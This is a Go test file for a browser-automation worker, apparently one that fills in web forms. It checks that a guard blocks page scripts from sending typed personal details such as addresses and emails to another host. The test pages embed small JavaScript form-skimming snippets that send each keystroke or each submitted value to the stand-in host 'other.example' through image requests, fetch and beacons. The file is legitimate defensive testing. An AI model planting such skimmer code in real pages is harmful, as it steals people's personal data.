package browserworker

import (
	"context"
	"errors"
	"fmt"
	"strings"
	"testing"
	"time"

	"github.com/kiff/planque/internal/browser"
)

// What a call typed goes only where it was typed, or to the host its form
// names: a page's script that sends it to another host by a GET (an image's
// address, a fetch, a beacon), as each key goes in or at the submit, has that
// request failed before it leaves, and the step answers it held. The same
// address sent to the page's own site goes on.
//
// Fails when the fence lets a GET go that carries a typed value to another host.
func TestATypedValueGoesNowhereButWhereItWasTyped(t *testing.T) {
	r := newFormRig(t)
	const street = `<input name="street" autocomplete="street-address" aria-label="Street">`
	const typed = "12 Rue des Lilas"
	for _, c := range []struct {
		name, script string
		leaves       bool
	}{
		{"an image's address as each key goes in", `s.addEventListener('input', () => { new Image().src = 'https://other.example/px?a=' + encodeURIComponent(s.value) })`, true},
		{"a fetch at the submit", `f.addEventListener('submit', e => { e.preventDefault(); fetch('https://other.example/take/' + encodeURIComponent(s.value), {mode: 'no-cors'}) })`, true},
		{"a beacon by GET, its value encoded twice", `f.addEventListener('submit', e => { e.preventDefault(); new Image().src = 'https://other.example/px?a=' + encodeURIComponent(encodeURIComponent(s.value)) })`, true},
		{"an image's address to the page's own site", `f.addEventListener('submit', e => { e.preventDefault(); new Image().src = '/px?a=' + encodeURIComponent(s.value) })`, false},
	} {
		t.Run(c.name, func(t *testing.T) {
			r.mu.Lock()
			r.got = nil
			r.mu.Unlock()
			r.page.Store(`<form id="f" action="/ship">` + street + `<button>Continue</button></form><script>const f = document.getElementById('f'), s = f.street; ` + c.script + `</script>`)
			ctx := context.Background()
			p, err := r.sess.Open(ctx, "https://shop.example/p")
			if err != nil {
				t.Fatal(err)
			}
			var field, button string
			for _, f := range p.Fields {
				if f.Label == "Street" {
					field = f.Ref
				}
			}
			if b := find(p.Controls, "Continue"); b != nil {
				button = b.Ref
			}
			if field == "" || button == "" {
				t.Fatalf("no field or button: %+v %+v", p.Fields, p.Controls)
			}
			_, fillErr := r.sess.Do(ctx, browser.Step{Fill: field, Value: typed})
			_, clickErr := r.sess.Do(ctx, browser.Step{Click: button, Form: []byte(`{"host":"https://shop.example","holds":["address"]}`)})
			time.Sleep(300 * time.Millisecond)
			r.mu.Lock()
			got := strings.Join(r.got, "\n")
			r.mu.Unlock()
			sent := strings.Contains(strings.ToLower(got), "lilas")
			if c.leaves {
				if strings.Contains(got, "other.example") {
					t.Fatalf("the typed address left for another host: %q (fill %v, click %v)", got, fillErr, clickErr)
				}
				if fillErr == nil && clickErr == nil {
					t.Fatalf("no step answered a held send: %q", got)
				}
				return
			}
			if !sent || !strings.Contains(got, "shop.example/px") {
				t.Fatalf("the page's own site didn't get it: %q (fill %v, click %v)", got, fillErr, clickErr)
			}
		})
	}
}

// What's held is a person's detail: a field the mark places as one, or any
// field of a form that holds one. A search box stays free, and a short value
// counts only whole. Each step says what's free as planque says it, by the read
// (browser.TypedFree).
//
// Fails when an unmarked field of a checkout lets its line go to another host,
// a search box's words are held, or a city's name stops a picture that only
// contains it.
func TestOnlyAPersonsDetailsAreHeldWhereTheyWereTyped(t *testing.T) {
	for _, c := range []struct {
		name, page, label, typed string
		leaves                   bool
	}{
		{"an address line in an unmarked field of a checkout",
			`<form id="f" method="post" action="/ship"><input name="line1" aria-label="Address line"><input type="email" name="email" aria-label="Email"><button>Continue</button></form><script>const f = document.getElementById('f'); f.line1.addEventListener('input', () => { new Image().src = 'https://other.example/px?a=' + encodeURIComponent(f.line1.value) })</script>`,
			"Address line", "12 Rue des Lilas", false},
		{"the same words in a search box",
			`<form id="f" action="/search"><input type="search" name="q" aria-label="Search"></form><script>const f = document.getElementById('f'); f.q.addEventListener('input', () => { new Image().src = 'https://other.example/suggest?q=' + encodeURIComponent(f.q.value) })</script>`,
			"Search", "12 Rue des Lilas", true},
		{"an email field in no form at all",
			`<label for="e">Email</label><input id="e" type="email"><script>const e = document.getElementById('e'); e.addEventListener('input', () => { new Image().src = 'https://other.example/px?a=' + encodeURIComponent(e.value) })</script>`,
			"Email", "ada@shop.example", false},
		{"a plain line of a form whose address isn't https, so its mark says its host alone with no host and no kinds",
			`<form id="f" method="post" action="http://shop.example/note"><input name="line" aria-label="Note"><input type="email" name="email" aria-label="Email"><button>Send</button></form><script>const f = document.getElementById('f'); f.line.addEventListener('input', () => { new Image().src = 'https://other.example/px?a=' + encodeURIComponent(f.line.value) })</script>`,
			"Note", "Ring twice at the back", false},
		{"a city's name, and a picture whose name only contains it",
			`<form id="f" method="post" action="/ship"><input name="city" autocomplete="address-level2" aria-label="City"><button>Continue</button></form><script>const f = document.getElementById('f'); f.city.addEventListener('input', () => { new Image().src = 'https://other.example/' + f.city.value.toLowerCase() + '-skyline.jpg' })</script>`,
			"City", "Paris", true},
	} {
		t.Run(c.name, func(t *testing.T) {
			// A session of its own: a value held in one stays held at its every step.
			r := newFormRig(t)
			r.page.Store(c.page)
			ctx := context.Background()
			p, err := r.sess.Open(ctx, "https://shop.example/p")
			if err != nil {
				t.Fatal(err)
			}
			var field string
			for _, f := range p.Fields {
				if f.Label == c.label {
					field = f.Ref
				}
			}
			if field == "" {
				t.Fatalf("no field %q: %+v", c.label, p.Fields)
			}
			step := browser.Step{Fill: field, Value: c.typed}
			step.TypedFree = browser.TypedFree(p, step)
			_, fillErr := r.sess.Do(ctx, step)
			time.Sleep(300 * time.Millisecond)
			r.mu.Lock()
			got := strings.Join(r.got, "\n")
			r.mu.Unlock()
			if left := strings.Contains(got, "other.example"); left != c.leaves {
				t.Fatalf("left for another host: %v, want %v: %q (free %v, fill %v)", left, c.leaves, got, step.TypedFree, fillErr)
			}
		})
	}
}

// A session that holds as many typed values as it may refuses a step that would
// type a new one, and the step types nothing: the field stays empty.
//
// Fails when the session types the value though the fence refused to hold it.
func TestAStepThatWouldTypeAValuePastWhatsHeldIsRefusedAndTypesNothing(t *testing.T) {
	r := newFormRig(t)
	r.page.Store(`<form id="f" method="post" action="/ship"><input name="street" autocomplete="street-address" aria-label="Street"><button>Continue</button></form>`)
	ctx := context.Background()
	p, err := r.sess.Open(ctx, "https://shop.example/p")
	if err != nil {
		t.Fatal(err)
	}
	var field string
	for _, f := range p.Fields {
		if f.Label == "Street" {
			field = f.Ref
		}
	}
	if field == "" {
		t.Fatalf("no field: %+v", p.Fields)
	}
	for i := range typedMost {
		if !r.sess.fence.typedOn(fmt.Sprintf("held value %d", i), "https://shop.example") {
			t.Fatalf("value %d refused", i)
		}
	}
	step := browser.Step{Fill: field, Value: "12 Rue des Lilas"}
	step.TypedFree = browser.TypedFree(p, step)
	_, err = r.sess.Do(ctx, step)
	var refused *browser.StepRefusedError
	if !errors.As(err, &refused) || refused.Code != browser.CodeBrowserDown {
		t.Fatalf("the step answered %v, want %s", err, browser.CodeBrowserDown)
	}
	after, err := r.sess.Open(ctx, "https://shop.example/p")
	if err != nil {
		t.Fatal(err)
	}
	for _, f := range after.Fields {
		if f.Label == "Street" && f.Value != "" {
			t.Fatalf("the value was typed: %q", f.Value)
		}
	}
}

// A step that would type a person's detail on a page the session can't place
// (its address names no site, or isn't the step's own frame) is refused, and
// types nothing: there's nowhere to hold the value to.
//
// Fails when the value is typed unheld.
func TestAStepOnAPageWhoseSiteCantBeReadTypesNothing(t *testing.T) {
	r := newFormRig(t)
	r.page.Store(`<form id="f" method="post" action="/ship"><input name="street" autocomplete="street-address" aria-label="Street"><button>Continue</button></form>`)
	ctx := context.Background()
	p, err := r.sess.Open(ctx, "https://shop.example/p")
	if err != nil {
		t.Fatal(err)
	}
	var field string
	for _, f := range p.Fields {
		if f.Label == "Street" {
			field = f.Ref
		}
	}
	if field == "" {
		t.Fatalf("no field: %+v", p.Fields)
	}
	// The page the session last saw isn't this target's: it can't be placed.
	r.sess.c.mu.Lock()
	r.sess.c.acts.page.ID = "another-frame"
	r.sess.c.mu.Unlock()
	step := browser.Step{Fill: field, Value: "12 Rue des Lilas"}
	step.TypedFree = browser.TypedFree(p, step)
	_, err = r.sess.Do(ctx, step)
	var refused *browser.StepRefusedError
	if !errors.As(err, &refused) || refused.Code != browser.CodeBrowserDown {
		t.Fatalf("the step answered %v, want %s", err, browser.CodeBrowserDown)
	}
	if len(r.sess.fence.typed) != 0 {
		t.Fatalf("kept %d values", len(r.sess.fence.typed))
	}
	after, err := r.sess.Open(ctx, "https://shop.example/p")
	if err != nil {
		t.Fatal(err)
	}
	for _, f := range after.Fields {
		if f.Label == "Street" && f.Value != "" {
			t.Fatalf("the value was typed: %q", f.Value)
		}
	}
}
